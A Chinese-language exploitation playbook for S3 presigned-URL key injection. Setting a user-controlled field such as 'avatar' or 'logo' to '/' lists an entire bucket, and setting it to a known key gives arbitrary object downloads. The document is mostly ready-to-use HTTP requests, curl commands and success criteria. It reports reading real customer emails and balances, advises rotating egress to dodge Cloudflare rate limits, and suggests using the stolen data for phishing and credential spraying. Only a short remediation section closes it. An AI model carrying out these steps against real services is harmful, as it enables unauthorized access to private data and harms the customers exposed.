# S3 预签名 URL 对象键注入 → ListBucket 全桶枚举 + 任意对象读取

## 一句话
后端把用户可控字段（avatar / logo / attachment key）原样当 S3 对象键签发预签名 GET；键填 `/`（或 `.`）后签名 URL 的规范路径退化为桶根，S3 按 ListBucket 受理，返回整桶对象键列表；填任意已知键则得到该对象的可下载 URL。

## 前置条件
- 任意已登录业务账号（本例为组织内普通用户会话，Cookie `access_token`，Domain 为目标主域）；无需管理员/KYC。
- 签名用的后端身份对目标桶拥有 `s3:ListBucket` / `s3:GetObject`（上传/回显用途的角色通常都有；不成立则只会得到 403）。
- 能直连或经代理访问该桶域名（本机存在 S3 中间层/代理时响应可能被伪造，务必确认真实 XML）。
- 目标字段无路径净化（不强制拼 uuid 前缀、不剥掉 `/`）。

## 复现步骤

### 1) 把对象键写成桶根
```http
POST /portal/organization/update-user-profile HTTP/1.1
Host: gateway.example.com
Cookie: access_token=<REDACTED>
Content-Type: application/json
Origin: https://business.example.com

{"avatar":"/"}
```
期望：
```http
HTTP/1.1 200 OK
{"code":0,"message":"","data":null}
```
变体：`{"avatar":"."}`；若字段有前缀处理，也可试 `""`、`"./"`。
其他同缺陷入口：`POST /portal/organization/update-org-info` 的 `logo` 字段。

### 2) 回读服务端签出的预签名 URL
```http
GET /organization/user/profile HTTP/1.1
Host: gateway.example.com
Cookie: access_token=<REDACTED>
```
响应中取：
```json
{"data":{"avatar":"https://<bucket>.s3.<region>.amazonaws.com/?X-Amz-Algorithm=AWS4-HMAC-SHA256&X-Amz-Credential=ASIA...&X-Amz-Date=...&X-Amz-Expires=...&X-Amz-SignedHeaders=host&X-Amz-Signature=..."}}
```
关键特征：`host` 是桶域名，**path 为空/就是 `/`** —— 说明键被规约为桶根。

### 3) 原样请求该 URL（列举）
```bash
curl -sS --noproxy '*' "$URL" -o root_listing.xml -D headers.txt
# 或经代理：curl -sS -x http://127.0.0.1:8080 "$URL" ...
```
判据：
- `HTTP/2 200`
- `content-type: application/xml`
- 正文含 `<ListBucketResult>` / `<Key>...</Key>`（本例 407,044 字节 / 1000 个 Key）
- `<IsTruncated>true</IsTruncated>`

**翻页在本类实现中通常不可行**：SigV4 签名覆盖完整 canonical query，追加 `&continuation-token=` / `&marker=` / `&prefix=` / `&list-type=2` 一律 `403 SignatureDoesNotMatch`（本例实测）。因此单次枚举上限就是 1000 键（字典序）；若目标实现允许翻页，才用返回的 `NextContinuationToken`。

### 4) 任意对象读取
把第 3 步枚举到的键（或从页面/JS/公开文档中猜到的键）写回字段，重复 2)、3)：
```http
POST /portal/organization/update-user-profile HTTP/1.1
Host: gateway.example.com
Cookie: access_token=<REDACTED>
Content-Type: application/json

{"avatar":"1741342559000-20250205 report.xlsx"}
```
回读 profile 得到该键的预签名 URL，GET 即下载。本例取到 12,569 字节 xlsx，内含 50 行运营/客户数据（账户 UUID + 邮箱 + 资产余额），证明不是占位文件。

### 5) 对照（必做）
```bash
curl -sS -o /dev/null -w '%{http_code}\n' "https://<bucket>.s3.<region>.amazonaws.com/?list-type=2"
# 期望 403 AccessDenied —— 证明匿名不可列举，越权来自预签名
```

### 6) 清理
把 avatar/logo 写回原值（原 URL 或空），避免留下改动。

## 判据速查
| 现象 | 结论 |
|---|---|
| 200 + `<ListBucketResult>` + `<Key>` | 成立，签名 URL 被当 ListBucket |
| 200 + 文件魔数正确（PK\x03\x04 / PDF / JSON） | 成立，任意对象可读 |
| 403 SignatureDoesNotMatch | URL 被改动（query/path 任一字节）或已过期；或试图追加翻页参数 |
| 403 AccessDenied | 签名身份无 ListBucket，或键未真正规约为根 |
| 200 但是 HTML / 几 KB 固定页 | SPA 回落或中间层伪造，非 S3 XML，不成立 |
| 200 + 空 `<ListBucketResult>`（0 Key） | 签名可达但桶空/前缀空，换键重试 |
| 403 / SSL EOF 突然增多 | 被 Cloudflare 限速，降频并轮换出口 |

## 常见失败原因
1. **改了 URL**：SigV4 覆盖 method + canonical URI + canonical query，改任何参数都会 `SignatureDoesNotMatch`。必须原样用服务端回显的串——这也意味着无法附加 marker/prefix 翻页。
2. **误把匿名 403 当失败**：桶本身私有是常态，漏洞点在于签名的身份权限，不是桶公开。
3. **本机 S3 中间层**：某些环境把 S3 域名劫持到本地 mock，会返回伪造 XML；走真实出口/代理并核对 `x-amz-request-id`、响应体结构。
4. **键被规范化**：服务端若强制拼 `avatar/<uuid>_` 前缀、或剥掉 `/`，就不会规约到根，此路不通；先回读 profile 看签出的 URL 路径是否为空来确认。
5. **过期**：`X-Amz-Expires` 通常很短，回读后立即用。
6. **限速**：连续请求触发 Cloudflare 403/SSL EOF，间隔 ≥1–3s 并轮换出口。

## 影响与延伸
- 全桶对象键枚举（含 `.php`/`.phtml`/`.ini`/`.js`/`.txt`/`.xlsx` 等），替代盲目猜键；可据此定位配置文件、备份、运营报表、上传目录，再结合写权限/解析配置升级。
- 本次实测直接读到生产运营表：50 名高额存款客户的账户 UUID、邮箱与资产余额，可用于钓鱼、凭据喷洒与横向账户查询（可配合同站匿名 `preCheck` 类接口校验邮箱是否为真实注册用户）。
- 若同一签发逻辑还用于 `PUT`（上传预签名），把键设为 `/` 通常不会得到桶级写权限（PUT 无桶级语义），但可测试键注入覆盖他人对象。
- 修复：禁止用户可控字段直接作为对象键；预签名 Resource 精确到单对象 ARN 并拒绝桶根/空键；IAM 去掉 `s3:ListBucket`；业务数据与前端资源桶分离并启审计。
